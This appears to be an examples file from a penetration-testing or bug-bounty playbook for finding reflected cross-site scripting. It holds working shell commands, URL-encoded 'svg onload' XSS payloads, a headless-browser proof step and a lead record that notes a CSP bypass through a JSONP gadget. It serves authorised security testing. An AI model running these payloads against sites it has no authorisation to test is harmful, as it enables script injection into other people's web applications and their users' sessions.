# reflected-xss — Examples

Target `app.target.com` in scope. Params from enumeration.

## Example 1 — Find reflections with a marker

```bash
D=target.com
OUT=outputs/vulns/$D
MARK='xq9z'
cat outputs/enumeration/$D/fuzz-targets.txt | qsreplace "$MARK'\"><zz" \
  | httpx -silent -mr "$MARK" | tee $OUT/xss-reflections.txt
```

## Example 2 — Context check + payload + browser proof

```bash
URL='https://app.$D/search?q='
# where does it land?
curl -s "${URL}xq9z" | grep -n 'xq9z'
# HTML body context -> payload:
curl -s "${URL}%22%3E%3Csvg%20onload%3Dalert(1)%3E" | grep -c 'svg onload'
# confirm execution + screenshot:
chromium --headless --disable-gpu --screenshot=$OUT/poc.png --window-size=1440,900 \
  "${URL}%22%3E%3Csvg%20onload%3Dalert(document.domain)%3E" 2>/dev/null
```

## Example 3 — Lead entry

```json
{ "endpoint": "https://app.target.com/search?q=", "param": "q",
  "context": "html-body", "filter": "none", "bypass": "n/a",
  "csp": "script-src 'self' (payload blocked) -> used JSONP gadget on whitelisted cdn",
  "proof": "alert(document.domain) fired, screenshot poc.png", "severity_hint": "medium-high" }
```

Log to `xss-leads.json` + `notes/session-<date>.md`.
